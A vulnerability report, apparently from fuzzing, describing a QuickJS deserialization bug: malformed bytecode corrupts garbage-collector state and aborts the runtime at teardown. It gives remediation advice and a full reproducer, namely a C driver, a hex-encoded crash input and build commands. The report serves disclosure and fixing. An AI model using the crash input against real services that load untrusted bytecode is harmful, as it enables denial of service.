**Root cause.** Malformed deserialization (inconsistent object-reference graph / refcounts) corrupts the reference counts or link state of objects in the GC list rt->gc_obj_list, so the JS_FreeRuntime teardown assertion list_empty(&rt->gc_obj_list) fails (quickjs.c:2464) and the process aborts with SIGABRT. This is layout-sensitive in-library state corruption driven by OOB reads/writes (same signal as the known poc_driver 'Assertion list_empty(&rt->gc_obj_list)' in the repro environment).

**Impact.** Assertion crash at runtime teardown (SIGABRT, exit 134), denial of service for hosts loading malicious bytecode. No direct information disclosure, but it indicates underlying undefined behavior (OOB reads/writes).

**Remediation.** The root fix is to eliminate the OOB reads/writes that corrupt refcounts / list state (the count-vs-allocation mismatches of VUL-1/4/7 etc.); short term, validate object-graph refcount consistency after deserialization completes.

**Reproduction.**

- PoC file: `afl_crashes/id:000005,sig:06,src:000026,time:83982,execs:2686,op:havoc,rep:5`
- Exit code: `134`

```
Running LLVMFuzzerInitialize ...
continue...
quickjs_readobject_fuzzer: /project/quickjs.c:2464: void JS_FreeRuntime(JSRuntime *): Assertion `list_empty(&rt->gc_obj_list)' failed.
(measured exit 134 / SIGABRT)
```

**Reproducer command.**

```bash
cat > driver.c <<'EOF'
#include "quickjs.h"
#include <stdio.h>
#include <stdlib.h>
#include <stdint.h>
static int n; static int ih(JSRuntime*r,void*o){return ++n>100;}
int main(int c,char**v){FILE*f=fopen(v[1],"rb");if(!f)return 0;fseek(f,0,SEEK_END);long z=ftell(f);fseek(f,0,SEEK_SET);uint8_t*b=malloc(z?z:1);fread(b,1,z,f);fclose(f);
JSRuntime*r=JS_NewRuntime();JSContext*x=JS_NewContext(r);JS_SetMemoryLimit(r,0x4000000);JS_SetMaxStackSize(r,0x10000);JS_SetInterruptHandler(r,ih,0);
const int F[4]={JS_READ_OBJ_BYTECODE,JS_READ_OBJ_BYTECODE|JS_READ_OBJ_REFERENCE,JS_READ_OBJ_REFERENCE,JS_READ_OBJ_BYTECODE|JS_READ_OBJ_REFERENCE|JS_READ_OBJ_SAB};
for(int i=0;i<4;i++){JSValue o=JS_ReadObject(x,b,z,F[i]);if(JS_IsException(o)){JSValue e=JS_GetException(x);JS_FreeValue(x,e);continue;}if(JS_VALUE_GET_TAG(o)==JS_TAG_MODULE)if(JS_ResolveModule(x,o)<0){JS_FreeValue(x,o);continue;}n=0;JSValue q=JS_EvalFunction(x,o);if(JS_IsException(q)){JSValue e=JS_GetException(x);JS_FreeValue(x,e);}else JS_FreeValue(x,q);}
JS_FreeContext(x);JS_FreeRuntime(r);return 0;}
EOF
echo '05000d0103000803000800020800040800000000000c00002727270100000001000000010000020800040800000000000c0000000100000001000000010010ffffffff070029' | xxd -r -p > poc.bin
clang -fsanitize=address,undefined -fno-sanitize-recover=all -fno-sanitize=function -fwrapv -D_GNU_SOURCE -DCONFIG_VERSION=\"2026-06-04\" -I. -w driver.c quickjs.c dtoa.c libregexp.c libunicode.c cutils.c quickjs-libc.c -lm -ldl -lpthread -o fuzzer
ASAN_OPTIONS=abort_on_error=1:detect_leaks=0 ./fuzzer poc.bin
# expected: quickjs.c:2464 Assertion `list_empty(&rt->gc_obj_list)' failed (SIGABRT / exit 134)
```

---
